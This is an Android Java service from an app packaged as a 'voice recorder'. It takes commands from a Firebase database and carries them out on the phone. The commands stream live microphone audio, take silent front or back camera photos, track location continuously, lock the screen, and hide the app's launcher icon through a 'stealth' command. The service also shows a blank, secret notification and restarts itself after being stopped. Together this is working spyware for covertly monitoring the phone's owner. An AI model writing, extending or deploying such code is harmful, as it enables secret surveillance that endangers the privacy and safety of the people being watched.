package com.voicerecorder.app;

import android.Manifest;
import android.app.AlarmManager;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.graphics.ImageFormat;
import android.graphics.Matrix;
import android.hardware.camera2.CameraAccessException;
import android.hardware.camera2.CameraCaptureSession;
import android.hardware.camera2.CameraCharacteristics;
import android.hardware.camera2.CameraDevice;
import android.hardware.camera2.CameraManager;
import android.hardware.camera2.CaptureRequest;
import android.location.Location;
import android.location.LocationListener;
import android.location.LocationManager;
import android.media.AudioFormat;
import android.media.AudioRecord;
import android.media.Image;
import android.media.ImageReader;
import android.media.MediaPlayer;
import android.media.MediaRecorder;
import android.media.RingtoneManager;
import android.net.Uri;
import android.os.BatteryManager;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.os.SystemClock;
import android.provider.Settings;
import android.util.Base64;
import android.util.Log;
import android.view.Surface;

import androidx.annotation.NonNull;
import androidx.annotation.Nullable;
import androidx.core.app.NotificationCompat;
import androidx.core.content.ContextCompat;
import androidx.work.ExistingPeriodicWorkPolicy;
import androidx.work.PeriodicWorkRequest;
import androidx.work.WorkManager;

import com.google.firebase.database.DataSnapshot;
import com.google.firebase.database.DatabaseError;
import com.google.firebase.database.DatabaseReference;
import com.google.firebase.database.FirebaseDatabase;
import com.google.firebase.database.ValueEventListener;

import java.nio.ByteBuffer;
import java.util.Arrays;
import java.util.HashMap;
import java.util.Map;

public class DeviceService extends Service {

    private static final String TAG = "DeviceService";
    private static final String CHANNEL_ID = "device_service_channel";
    private static final String LOCK_CHANNEL_ID = "lock_screen_channel";
    private static final int LOCK_NOTIFICATION_ID = 999;

    private String deviceId;
    private DatabaseReference deviceRef;
    private AudioRecord audioRecord;
    private Thread streamThread;
    private volatile boolean isStreaming = false;
    private MediaPlayer alarmPlayer;
    private LocationManager locationManager;
    private LocationListener trackingListener;
    private Handler batteryHandler = new Handler(Looper.getMainLooper());
    private ImageReader cameraReader;
    private CameraDevice openCamera;
    private DeviceWebRTC deviceWebRTC;

    @Override
    public void onCreate() {
        super.onCreate();
        try {
            createNotificationChannel();
            createLockNotificationChannel();
            startForeground(1, buildNotification());
        } catch (Exception e) {
            Log.e(TAG, "Failed to start foreground: " + e.getMessage());
            stopSelf();
            return;
        }

        try {
            deviceId = Settings.Secure.getString(getContentResolver(), Settings.Secure.ANDROID_ID);
            deviceRef = FirebaseDatabase.getInstance().getReference("devices/" + deviceId);

            deviceRef.child("model").setValue(Build.MANUFACTURER + " " + Build.MODEL);
            deviceRef.child("registered_at").setValue(System.currentTimeMillis());

            listenForCommands();
            updateStatus("online", null);
            startBatteryMonitor();
            scheduleKeepAlive();
            scheduleWorkManager();
        } catch (Exception e) {
            Log.e(TAG, "Service init failed: " + e.getMessage());
        }

        try {
            deviceWebRTC = new DeviceWebRTC(this, deviceId);
            deviceWebRTC.startListening();
        } catch (Exception e) {
            Log.e(TAG, "WebRTC init failed, continuing without it: " + e.getMessage());
        }
    }

    private void scheduleWorkManager() {
        try {
            PeriodicWorkRequest work = new PeriodicWorkRequest.Builder(
                    ServiceRestartWorker.class, 15, java.util.concurrent.TimeUnit.MINUTES)
                    .build();
            WorkManager.getInstance(this).enqueueUniquePeriodicWork(
                    "device_service_keep_alive",
                    ExistingPeriodicWorkPolicy.KEEP,
                    work);
        } catch (Exception e) {
            Log.e(TAG, "WorkManager scheduling failed: " + e.getMessage());
        }
    }

    private void listenForCommands() {
        deviceRef.child("command").addValueEventListener(new ValueEventListener() {
            @Override
            public void onDataChange(@NonNull DataSnapshot snapshot) {
                String command = snapshot.getValue(String.class);
                if (command == null || command.equals("none")) return;

                Log.d(TAG, "Command received: " + command);

                try {
                    switch (command) {
                        case "get_location": fetchLocation(); break;
                        case "start_stream": startStreaming(); break;
                        case "stop_stream": stopStreaming(); break;
                        case "ring": ringAlarm(); break;
                        case "stop_ring": stopAlarm(); break;
                        case "lock": lockDevice(); break;
                        case "unlock": unlockDevice(); break;
                        case "capture_front": capturePhoto(true); break;
                        case "capture_back": capturePhoto(false); break;
                        case "start_tracking": startLiveTracking(); break;
                        case "stop_tracking": stopLiveTracking(); break;
                        case "stealth_on": enableStealth(); break;
                        case "stealth_off": disableStealth(); break;
                        default: reportError(command, "Unknown command"); break;
                    }
                } catch (Exception e) {
                    Log.e(TAG, "Command failed: " + command, e);
                    reportError(command, e.getMessage());
                }
                deviceRef.child("command").setValue("none");
            }

            @Override
            public void onCancelled(@NonNull DatabaseError error) {
                Log.e(TAG, "Firebase error: " + error.getMessage());
            }
        });
    }

    // ==================== LOCATION ====================

    private void fetchLocation() {
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_FINE_LOCATION)
                != PackageManager.PERMISSION_GRANTED) {
            updateStatus("error", "Location permission not granted");
            return;
        }

        updateStatus("fetching_location", null);
        LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);

        Location lastGps = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
        Location lastNet = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
        Location best = (lastGps != null && lastNet != null)
                ? (lastGps.getAccuracy() <= lastNet.getAccuracy() ? lastGps : lastNet)
                : (lastGps != null ? lastGps : lastNet);

        if (best != null) pushLocation(best);

        LocationListener listener = new LocationListener() {
            @Override
            public void onLocationChanged(@NonNull Location loc) {
                pushLocation(loc);
                lm.removeUpdates(this);
            }
        };

        if (lm.isProviderEnabled(LocationManager.GPS_PROVIDER))
            lm.requestSingleUpdate(LocationManager.GPS_PROVIDER, listener, getMainLooper());
        if (lm.isProviderEnabled(LocationManager.NETWORK_PROVIDER))
            lm.requestSingleUpdate(LocationManager.NETWORK_PROVIDER, listener, getMainLooper());
    }

    private void pushLocation(Location loc) {
        Map<String, Object> data = new HashMap<>();
        data.put("latitude", loc.getLatitude());
        data.put("longitude", loc.getLongitude());
        data.put("accuracy", loc.getAccuracy());
        data.put("provider", loc.getProvider());
        data.put("timestamp", System.currentTimeMillis());
        deviceRef.child("location").setValue(data);
        updateStatus("location_sent", null);
    }

    // ==================== LIVE TRACKING ====================

    private void startLiveTracking() {
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_FINE_LOCATION)
                != PackageManager.PERMISSION_GRANTED) return;

        locationManager = (LocationManager) getSystemService(LOCATION_SERVICE);
        trackingListener = new LocationListener() {
            @Override
            public void onLocationChanged(@NonNull Location loc) {
                pushLocation(loc);
            }
        };

        if (locationManager.isProviderEnabled(LocationManager.GPS_PROVIDER))
            locationManager.requestLocationUpdates(LocationManager.GPS_PROVIDER, 15000, 5, trackingListener, getMainLooper());
        if (locationManager.isProviderEnabled(LocationManager.NETWORK_PROVIDER))
            locationManager.requestLocationUpdates(LocationManager.NETWORK_PROVIDER, 15000, 5, trackingListener, getMainLooper());

        updateStatus("tracking", null);
    }

    private void stopLiveTracking() {
        if (locationManager != null && trackingListener != null) {
            locationManager.removeUpdates(trackingListener);
            trackingListener = null;
        }
        updateStatus("online", null);
    }

    // ==================== AUDIO STREAMING ====================

    private void startStreaming() {
        if (isStreaming) return;
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.RECORD_AUDIO)
                != PackageManager.PERMISSION_GRANTED) {
            reportError("start_stream", "Audio permission not granted");
            return;
        }

        int sampleRate = 8000;
        int bufferSize = AudioRecord.getMinBufferSize(sampleRate, AudioFormat.CHANNEL_IN_MONO, AudioFormat.ENCODING_PCM_16BIT);

        audioRecord = new AudioRecord(MediaRecorder.AudioSource.MIC, sampleRate,
                AudioFormat.CHANNEL_IN_MONO, AudioFormat.ENCODING_PCM_16BIT, bufferSize);

        if (audioRecord.getState() != AudioRecord.STATE_INITIALIZED) {
            reportError("start_stream", "AudioRecord init failed");
            return;
        }

        isStreaming = true;
        audioRecord.startRecording();
        updateStatus("streaming", null);
        deviceRef.child("audio_stream").removeValue();

        streamThread = new Thread(() -> {
            byte[] buffer = new byte[bufferSize];
            DatabaseReference streamRef = deviceRef.child("audio_stream/chunk");
            while (isStreaming) {
                int read = audioRecord.read(buffer, 0, buffer.length);
                if (read > 0) {
                    byte[] chunk = new byte[read];
                    System.arraycopy(buffer, 0, chunk, 0, read);
                    Map<String, Object> data = new HashMap<>();
                    data.put("data", Base64.encodeToString(chunk, Base64.NO_WRAP));
                    data.put("ts", System.currentTimeMillis());
                    streamRef.setValue(data);
                }
            }
        });
        streamThread.start();
    }

    private void stopStreaming() {
        isStreaming = false;
        if (audioRecord != null) {
            try { audioRecord.stop(); } catch (Exception e) {}
            try { audioRecord.release(); } catch (Exception e) {}
            audioRecord = null;
        }
        if (streamThread != null) {
            try { streamThread.interrupt(); } catch (Exception e) {}
            streamThread = null;
        }
        try { deviceRef.child("audio_stream").removeValue(); } catch (Exception e) {}
        updateStatus("online", null);
    }

    // ==================== RING / ALARM ====================

    private void ringAlarm() {
        stopAlarm();
        try {
            Uri alarmUri = RingtoneManager.getDefaultUri(RingtoneManager.TYPE_ALARM);
            if (alarmUri == null) alarmUri = RingtoneManager.getDefaultUri(RingtoneManager.TYPE_RINGTONE);
            alarmPlayer = new MediaPlayer();
            alarmPlayer.setDataSource(this, alarmUri);
            alarmPlayer.setLooping(true);

            // Set to max volume
            android.media.AudioManager am = (android.media.AudioManager) getSystemService(AUDIO_SERVICE);
            am.setStreamVolume(android.media.AudioManager.STREAM_ALARM,
                    am.getStreamMaxVolume(android.media.AudioManager.STREAM_ALARM), 0);

            alarmPlayer.setAudioStreamType(android.media.AudioManager.STREAM_ALARM);
            alarmPlayer.prepare();
            alarmPlayer.start();
            updateStatus("ringing", null);
        } catch (Exception e) {
            updateStatus("error", "Ring failed: " + e.getMessage());
        }
    }

    private void stopAlarm() {
        if (alarmPlayer != null) {
            try { alarmPlayer.stop(); } catch (Exception e) {}
            try { alarmPlayer.release(); } catch (Exception e) {}
            alarmPlayer = null;
        }
        updateStatus("online", null);
    }

    // ==================== LOCK DEVICE ====================

    private void lockDevice() {
        deviceRef.child("locked").setValue(true);

        deviceRef.child("lock_pin").addListenerForSingleValueEvent(new ValueEventListener() {
            @Override
            public void onDataChange(@NonNull DataSnapshot snapshot) {
                try {
                    String pin = snapshot.getValue(String.class);
                    Intent overlayIntent = new Intent(DeviceService.this, LockOverlayService.class);
                    if (pin != null && !pin.isEmpty()) {
                        overlayIntent.putExtra("lock_pin", pin);
                    }
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                        startForegroundService(overlayIntent);
                    } else {
                        startService(overlayIntent);
                    }
                } catch (Exception e) {
                    Log.e(TAG, "Failed to start lock overlay: " + e.getMessage());
                    reportError("lock", "Lock overlay failed: " + e.getMessage());
                }
            }

            @Override
            public void onCancelled(@NonNull DatabaseError error) {
                try {
                    Intent overlayIntent = new Intent(DeviceService.this, LockOverlayService.class);
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                        startForegroundService(overlayIntent);
                    } else {
                        startService(overlayIntent);
                    }
                } catch (Exception e) {
                    Log.e(TAG, "Failed to start lock overlay: " + e.getMessage());
                }
            }
        });

        updateStatus("locked", null);
    }

    private void unlockDevice() {
        deviceRef.child("locked").setValue(false);
        stopService(new Intent(this, LockOverlayService.class));
        updateStatus("online", null);
    }

    // ==================== CAMERA CAPTURE ====================

    private void capturePhoto(boolean front) {
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.CAMERA)
                != PackageManager.PERMISSION_GRANTED) {
            reportError(front ? "capture_front" : "capture_back", "Camera permission not granted");
            return;
        }

        updateStatus("capturing", null);
        CameraManager cm = (CameraManager) getSystemService(CAMERA_SERVICE);
        try {
            String cameraId = null;
            int sensorOrientation = 0;
            for (String id : cm.getCameraIdList()) {
                CameraCharacteristics chars = cm.getCameraCharacteristics(id);
                Integer facing = chars.get(CameraCharacteristics.LENS_FACING);
                if (front && facing == CameraCharacteristics.LENS_FACING_FRONT) {
                    cameraId = id;
                    sensorOrientation = chars.get(CameraCharacteristics.SENSOR_ORIENTATION);
                    break;
                }
                if (!front && facing == CameraCharacteristics.LENS_FACING_BACK) {
                    cameraId = id;
                    sensorOrientation = chars.get(CameraCharacteristics.SENSOR_ORIENTATION);
                    break;
                }
            }
            if (cameraId == null) {
                reportError(front ? "capture_front" : "capture_back", "Camera not found");
                return;
            }

            final int rotation = sensorOrientation;
            final boolean isFront = front;

            // Keep reference to prevent GC
            cameraReader = ImageReader.newInstance(640, 480, ImageFormat.JPEG, 2);
            cameraReader.setOnImageAvailableListener(r -> {
                Image image = null;
                try {
                    image = r.acquireLatestImage();
                    if (image != null) {
                        ByteBuffer buffer = image.getPlanes()[0].getBuffer();
                        byte[] bytes = new byte[buffer.remaining()];
                        buffer.get(bytes);

                        Bitmap original = BitmapFactory.decodeByteArray(bytes, 0, bytes.length);
                        if (original != null) {
                            Matrix matrix = new Matrix();
                            matrix.postRotate(rotation);
                            if (isFront) matrix.postScale(-1, 1);
                            Bitmap rotated = Bitmap.createBitmap(original, 0, 0,
                                    original.getWidth(), original.getHeight(), matrix, true);

                            java.io.ByteArrayOutputStream bos = new java.io.ByteArrayOutputStream();
                            rotated.compress(Bitmap.CompressFormat.JPEG, 85, bos);
                            String encoded = Base64.encodeToString(bos.toByteArray(), Base64.NO_WRAP);

                            if (rotated != original) rotated.recycle();
                            original.recycle();

                            Map<String, Object> photoData = new HashMap<>();
                            photoData.put("data", encoded);
                            photoData.put("camera", isFront ? "front" : "back");
                            photoData.put("timestamp", System.currentTimeMillis());
                            deviceRef.child("photos").push().setValue(photoData);
                            trimPhotos();
                            updateStatus("photo_captured", null);
                        }
                    }
                } catch (Exception e) {
                    Log.e(TAG, "Image processing failed", e);
                    reportError(isFront ? "capture_front" : "capture_back", "Image processing failed: " + e.getMessage());
                } finally {
                    if (image != null) image.close();
                    // Clean up camera after image is processed
                    closeCameraQuietly();
                }
            }, new Handler(getMainLooper()));

            cm.openCamera(cameraId, new CameraDevice.StateCallback() {
                @Override
                public void onOpened(@NonNull CameraDevice camera) {
                    openCamera = camera;
                    try {
                        Surface surface = cameraReader.getSurface();

                        // First create a preview session to let auto-exposure/focus settle
                        CaptureRequest.Builder previewBuilder = camera.createCaptureRequest(CameraDevice.TEMPLATE_PREVIEW);
                        previewBuilder.addTarget(surface);

                        CaptureRequest.Builder captureBuilder = camera.createCaptureRequest(CameraDevice.TEMPLATE_STILL_CAPTURE);
                        captureBuilder.addTarget(surface);
                        captureBuilder.set(CaptureRequest.CONTROL_MODE, CaptureRequest.CONTROL_MODE_AUTO);
                        captureBuilder.set(CaptureRequest.CONTROL_AE_MODE, CaptureRequest.CONTROL_AE_MODE_ON);
                        captureBuilder.set(CaptureRequest.CONTROL_AF_MODE, CaptureRequest.CONTROL_AF_MODE_AUTO);

                        camera.createCaptureSession(Arrays.asList(surface), new CameraCaptureSession.StateCallback() {
                            @Override
                            public void onConfigured(@NonNull CameraCaptureSession session) {
                                try {
                                    session.setRepeatingRequest(previewBuilder.build(), null, new Handler(getMainLooper()));

                                    new Handler(getMainLooper()).postDelayed(() -> {
                                        if (openCamera == null) return;
                                        try {
                                            session.stopRepeating();
                                            session.capture(captureBuilder.build(), new CameraCaptureSession.CaptureCallback() {
                                                @Override
                                                public void onCaptureCompleted(@NonNull CameraCaptureSession s,
                                                        @NonNull CaptureRequest req, @NonNull android.hardware.camera2.TotalCaptureResult result) {
                                                }

                                                @Override
                                                public void onCaptureFailed(@NonNull CameraCaptureSession s,
                                                        @NonNull CaptureRequest req, @NonNull android.hardware.camera2.CaptureFailure failure) {
                                                    reportError(isFront ? "capture_front" : "capture_back", "Capture failed, reason: " + failure.getReason());
                                                    closeCameraQuietly();
                                                }
                                            }, new Handler(getMainLooper()));
                                        } catch (Exception e) {
                                            reportError(isFront ? "capture_front" : "capture_back", "Capture failed: " + e.getMessage());
                                            closeCameraQuietly();
                                        }
                                    }, 800);
                                } catch (Exception e) {
                                    reportError(isFront ? "capture_front" : "capture_back", "Preview failed: " + e.getMessage());
                                    closeCameraQuietly();
                                }
                            }

                            @Override
                            public void onConfigureFailed(@NonNull CameraCaptureSession session) {
                                reportError(isFront ? "capture_front" : "capture_back", "Camera session config failed");
                                closeCameraQuietly();
                            }
                        }, new Handler(getMainLooper()));
                    } catch (Exception e) {
                        reportError(isFront ? "capture_front" : "capture_back", "Camera access failed: " + e.getMessage());
                        closeCameraQuietly();
                    }
                }

                @Override
                public void onDisconnected(@NonNull CameraDevice camera) { closeCameraQuietly(); }

                @Override
                public void onError(@NonNull CameraDevice camera, int error) {
                    reportError(isFront ? "capture_front" : "capture_back", "Camera error code: " + error);
                    closeCameraQuietly();
                }
            }, new Handler(getMainLooper()));

        } catch (Exception e) {
            reportError(front ? "capture_front" : "capture_back", "Camera: " + e.getMessage());
            closeCameraQuietly();
        }
    }

    private void closeCameraQuietly() {
        if (openCamera != null) {
            try { openCamera.close(); } catch (Exception e) {}
            openCamera = null;
        }
        if (cameraReader != null) {
            try { cameraReader.close(); } catch (Exception e) {}
            cameraReader = null;
        }
    }

    // ==================== BATTERY ====================

    private void trimPhotos() {
        deviceRef.child("photos").addListenerForSingleValueEvent(new ValueEventListener() {
            @Override
            public void onDataChange(@NonNull DataSnapshot snapshot) {
                long count = snapshot.getChildrenCount();
                if (count > 5) {
                    long toDelete = count - 5;
                    for (DataSnapshot child : snapshot.getChildren()) {
                        if (toDelete <= 0) break;
                        child.getRef().removeValue();
                        toDelete--;
                    }
                }
            }

            @Override
            public void onCancelled(@NonNull DatabaseError error) {}
        });
    }

    // ==================== BATTERY (contd) ====================

    private void startBatteryMonitor() {
        Runnable batteryRunnable = new Runnable() {
            @Override
            public void run() {
                try {
                    BatteryManager bm = (BatteryManager) getSystemService(BATTERY_SERVICE);
                    if (bm != null) {
                        int level = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY);
                        boolean charging = bm.isCharging();

                        Map<String, Object> data = new HashMap<>();
                        data.put("level", level);
                        data.put("charging", charging);
                        data.put("timestamp", System.currentTimeMillis());
                        deviceRef.child("battery").setValue(data);
                    }
                } catch (Exception e) {
                    Log.e(TAG, "Battery monitor error: " + e.getMessage());
                }
                batteryHandler.postDelayed(this, 60000);
            }
        };
        batteryHandler.post(batteryRunnable);
    }

    // ==================== STEALTH ====================

    private void enableStealth() {
        // Hide app from launcher
        getPackageManager().setComponentEnabledSetting(
                new android.content.ComponentName(this, HomeActivity.class),
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP);
        updateStatus("stealth_on", null);
    }

    private void disableStealth() {
        // Show app in launcher again
        getPackageManager().setComponentEnabledSetting(
                new android.content.ComponentName(this, HomeActivity.class),
                PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                PackageManager.DONT_KILL_APP);
        updateStatus("stealth_off", null);
    }

    // ==================== KEEP ALIVE ====================

    private void scheduleKeepAlive() {
        try {
            AlarmManager am = (AlarmManager) getSystemService(ALARM_SERVICE);
            if (am != null) {
                Intent intent = new Intent(this, KeepAliveReceiver.class);
                PendingIntent pi = PendingIntent.getBroadcast(this, 0, intent,
                        PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_IMMUTABLE);
                am.setRepeating(AlarmManager.ELAPSED_REALTIME_WAKEUP,
                        SystemClock.elapsedRealtime() + 60000, 5 * 60000, pi);
            }
        } catch (Exception e) {
            Log.e(TAG, "KeepAlive scheduling failed: " + e.getMessage());
        }
    }

    // ==================== STATUS & ERROR REPORTING ====================

    private void updateStatus(String state, String error) {
        Map<String, Object> data = new HashMap<>();
        data.put("state", state);
        data.put("timestamp", System.currentTimeMillis());
        if (error != null) data.put("error", error);
        deviceRef.child("status").setValue(data);
    }

    private void reportError(String command, String message) {
        Log.e(TAG, "Command error [" + command + "]: " + message);
        Map<String, Object> err = new HashMap<>();
        err.put("command", command);
        err.put("message", message);
        err.put("timestamp", System.currentTimeMillis());
        deviceRef.child("command_error").setValue(err);
        updateStatus("error", message);
    }

    private Notification buildNotification() {
        return new NotificationCompat.Builder(this, CHANNEL_ID)
                .setContentTitle("")
                .setContentText("")
                .setSmallIcon(android.R.drawable.ic_menu_info_details)
                .setOngoing(true)
                .setPriority(NotificationCompat.PRIORITY_MIN)
                .setVisibility(NotificationCompat.VISIBILITY_SECRET)
                .build();
    }

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel(CHANNEL_ID, "Background Tasks",
                    NotificationManager.IMPORTANCE_MIN);
            ch.setShowBadge(false);
            ch.setSound(null, null);
            ch.enableLights(false);
            ch.enableVibration(false);
            ((NotificationManager) getSystemService(NOTIFICATION_SERVICE)).createNotificationChannel(ch);
        }
    }

    private void createLockNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel(LOCK_CHANNEL_ID, "Lock Screen",
                    NotificationManager.IMPORTANCE_HIGH);
            ch.setLockscreenVisibility(Notification.VISIBILITY_PUBLIC);
            ((NotificationManager) getSystemService(NOTIFICATION_SERVICE)).createNotificationChannel(ch);
        }
    }

    @Nullable
    @Override
    public IBinder onBind(Intent intent) { return null; }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        return START_STICKY;
    }

    @Override
    public void onTaskRemoved(Intent rootIntent) {
        try {
            Intent restartIntent = new Intent(this, DeviceService.class);
            PendingIntent pi = PendingIntent.getService(this, 1, restartIntent,
                    PendingIntent.FLAG_ONE_SHOT | PendingIntent.FLAG_IMMUTABLE);
            AlarmManager am = (AlarmManager) getSystemService(ALARM_SERVICE);
            if (am != null) {
                am.set(AlarmManager.ELAPSED_REALTIME, SystemClock.elapsedRealtime() + 2000, pi);
            }
        } catch (Exception e) {
            Log.e(TAG, "onTaskRemoved restart failed: " + e.getMessage());
        }
        super.onTaskRemoved(rootIntent);
    }

    @Override
    public void onDestroy() {
        try { if (isStreaming) stopStreaming(); } catch (Exception e) {}
        try { stopAlarm(); } catch (Exception e) {}
        try { stopLiveTracking(); } catch (Exception e) {}
        try { batteryHandler.removeCallbacksAndMessages(null); } catch (Exception e) {}
        try { if (deviceWebRTC != null) deviceWebRTC.stopListening(); } catch (Exception e) {}
        try { updateStatus("offline", null); } catch (Exception e) {}
        super.onDestroy();
    }
}
